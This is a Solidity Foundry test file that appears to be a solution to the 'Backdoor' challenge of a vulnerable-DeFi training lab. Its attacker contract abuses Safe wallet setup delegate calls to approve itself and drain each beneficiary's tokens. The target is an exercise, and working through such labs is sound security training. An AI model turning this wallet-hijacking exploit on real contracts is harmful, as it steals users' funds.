// SPDX-License-Identifier: MIT
pragma solidity =0.8.25;

import {Test} from "forge-std/Test.sol";
import {Safe} from "@safe-global/safe-smart-account/contracts/Safe.sol";
import {SafeProxyFactory} from "@safe-global/safe-smart-account/contracts/proxies/SafeProxyFactory.sol";
import {SafeProxy} from "@safe-global/safe-smart-account/contracts/proxies/SafeProxy.sol";
import {IProxyCreationCallback} from "@safe-global/safe-smart-account/contracts/proxies/IProxyCreationCallback.sol";
import {DamnValuableToken} from "../../src/DamnValuableToken.sol";
import {WalletRegistry} from "../../src/backdoor/WalletRegistry.sol";

contract BackdoorAttacker {
    DamnValuableToken public token;
    SafeProxyFactory public factory;
    address public singletonCopy;
    WalletRegistry public registry;
    address public recovery;
    address[] public users;

    constructor(
        DamnValuableToken _token,
        SafeProxyFactory _factory,
        address _singletonCopy,
        WalletRegistry _registry,
        address _recovery,
        address[] memory _users
    ) {
        token = _token;
        factory = _factory;
        singletonCopy = _singletonCopy;
        registry = _registry;
        recovery = _recovery;
        users = _users;
    }

    function attack() external {
        for (uint256 i = 0; i < users.length; i++) {
            address user = users[i];

            bytes memory initializer = abi.encodeWithSignature(
                "setup(address[],uint256,address,bytes,address,address,uint256,address)",
                _toArray(user),
                1,
                address(this),
                abi.encodeWithSignature(
                    "approveAllDvtTokens(address,address)",
                    address(token),
                    address(this)
                ),
                address(0),
                address(0),
                0,
                address(0)
            );

            SafeProxy proxy = factory.createProxyWithCallback(
                singletonCopy,
                initializer,
                1,
                IProxyCreationCallback(address(registry))
            );

            token.transferFrom(
                address(proxy),
                recovery,
                token.balanceOf(address(proxy))
            );
        }
    }

    function approveAllDvtTokens(DamnValuableToken _token, address spender) external {
        _token.approve(spender, type(uint256).max);
    }

    function _toArray(address addr) private pure returns (address[] memory arr) {
        arr = new address[](1);
        arr[0] = addr;
    }

    receive() external payable {}
}

contract BackdoorChallenge is Test {
    address deployer = makeAddr("deployer");
    address player = makeAddr("player");
    address recovery = makeAddr("recovery");
    address[] users = [makeAddr("alice"), makeAddr("bob"), makeAddr("charlie"), makeAddr("david")];

    uint256 constant AMOUNT_TOKENS_DISTRIBUTED = 40e18;

    DamnValuableToken token;
    Safe singletonCopy;
    SafeProxyFactory walletFactory;
    WalletRegistry walletRegistry;
    BackdoorAttacker attacker;

    modifier checkSolvedByPlayer() {
        vm.startPrank(player, player);
        _;
        vm.stopPrank();
        _isSolved();
    }

    function setUp() public {
        startHoax(deployer);
        singletonCopy = new Safe();
        walletFactory = new SafeProxyFactory();
        token = new DamnValuableToken();
        walletRegistry = new WalletRegistry(address(singletonCopy), address(walletFactory), address(token), users);
        token.transfer(address(walletRegistry), AMOUNT_TOKENS_DISTRIBUTED);
        attacker = new BackdoorAttacker(
            token,
            walletFactory,
            address(singletonCopy),
            walletRegistry,
            recovery,
            users
        );
        vm.stopPrank();
    }

    function test_assertInitialState() public {
        assertEq(walletRegistry.owner(), deployer);
        assertEq(token.balanceOf(address(walletRegistry)), AMOUNT_TOKENS_DISTRIBUTED);
        for (uint256 i = 0; i < users.length; i++) {
            assertTrue(walletRegistry.beneficiaries(users[i]));
            vm.expectRevert(bytes4(hex"82b42900"));
            vm.prank(users[i]);
            walletRegistry.addBeneficiary(users[i]);
        }
    }

    function test_backdoor() public checkSolvedByPlayer {
        attacker.attack();
    }

    function _isSolved() private view {
        assertEq(vm.getNonce(player), 1, "Player executed more than one tx");
        for (uint256 i = 0; i < users.length; i++) {
            address wallet = walletRegistry.wallets(users[i]);
            assertTrue(wallet != address(0), "User didn't register a wallet");
            assertFalse(walletRegistry.beneficiaries(users[i]));
        }
        assertEq(token.balanceOf(recovery), AMOUNT_TOKENS_DISTRIBUTED);
    }
}
